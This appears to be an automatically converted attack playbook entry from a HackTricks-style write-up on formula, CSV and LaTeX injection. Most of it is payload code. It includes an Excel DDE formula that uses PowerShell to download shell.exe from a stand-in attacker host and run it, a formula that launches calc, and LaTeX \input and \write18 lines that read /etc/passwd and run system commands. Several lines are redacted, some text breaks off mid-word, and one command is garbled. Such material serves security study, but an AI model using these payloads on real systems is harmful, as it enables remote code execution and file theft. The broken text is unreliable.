---
id: challenge-formula-csv-doc-latex-ghostscript-injection-b0ed8e
name: Formula/CSV/Doc/LaTeX/GhostScript Injection
description: If your input is being reflected inside CSV files (or any other file that is probably going to be opened by Excel), you maybe able to put Excel formulas that will be executed when the user opens the file or when the user clicks on some link inside the excel sheet. {% hint style="danger" %} Nowadays Excel will alert (several times) the user when something is loaded from outside the Excel in order to prevent him to from malicious action. Therefore, special effort on Social Engineering must be applied to he final payload. {% endhint %}
category: web
triggers: [formula csv doc latex ghostscript injection, xss, unknown, formula, csv, doc, latex, ghostscript, injection]
tools: [wget, strings, file]
artifacts: [.ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-5cea5fa3941b
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Formula/CSV/Doc/LaTeX/GhostScript Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-5cea5fa3941b.json` (`TECH-1F65FA0EA8F58445`)
**Source validation:** `imported`

## When to use

- Formula/CSV/Doc/LaTeX/GhostScript Injection
- xss
- Unknown

## Steps

### 1. RCE

Check the original post for further details. In specific configurations or older versions of Excel, a feature called Dynamic Data Exchange (DDE) can be exploited for executing arbitrary commands. To leverage this, the following settings must be enabled: Navigate to File → Options → Trust Center → Trust Center Settings → External Content, and enable Dynamic Data Exchange Server Launch. When a spreadsheet with the malicious payload is opened (and if the user accepts the warnings), the payload is e Documented artifact: =cmd|' /C calc'!xxx

### 2. RCE (command 2)

Check the original post for further details. In specific configurations or older versions of Excel, a feature called Dynamic Data Exchange (DDE) can be exploited for executing arbitrary commands. To leverage this, the following settings must be enabled: Navigate to File → Options → Trust Center → Trust Center Settings → External Content, and enable Dynamic Data Exchange Server Launch. When a spreadsheet with the malicious payload is opened (and if the user accepts the warnings), the payload is e

```bash
=cmd|' /C powershell Invoke-WebRequest "http://www.attacker.com/shell.exe" -OutFile "$env:Temp\shell.exe"; Start-Process "$env:Temp\shell.exe"'!A1
```

### 3. Read file

You might need to adjust injection with wrappers as \[ or $.

```bash
\<REDACTED_FLAG>
\<REDACTED_FLAG> # load .tex file
\<REDACTED_FLAG>
\<REDACTED_FLAG>
\<REDACTED_FLAG>
```

### 4. Command execution

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>

\input{|"/bin/hostname"}
\input{|"extractbb /etc/passwd > /tmp/b.tex"}

# allowed mpost command RCE
\<REDACTED_FLAG>\<REDACTED_FLAG>
\immediate\write18{mpost -ini "-tex=bash -c (id;uname${IFS}-sm)>/tmp/pwn" "x.mp"}
\<REDACTED_FLAG>

# If mpost is not allowed there are other commands you might be able to execute
## Just get the version
\input{|"bibtex8 --version > /tmp/b.tex"}
## Search the file pdfetex.ini
\input{|"kpsewhich pdfetex.ini > /tmp/b.tex"}
## Get env var value
\input{|"kpsewhich -expand-var=$HOSTNAME > /tmp/b.tex"}
## Get the value of shell_escape_commands without needing to read pdfetex.ini
\input{|"kpsewhich --var-value=shell_escape_commands > /tmp/b.tex"}
```

### 5. Command execution (command 2)

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>
```

### 6. Command execution (command 3)

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\input|ls|base4
\input{|"/bin/hostname"}
```

### 7. Cross Site Scripting

From @EdOverflow

```bash
\<REDACTED_FLAG>
\<REDACTED_FLAG>{placeholder}
```

## Placeholders to review

`REDACTED_FLAG`, `IFS`, `HOSTNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
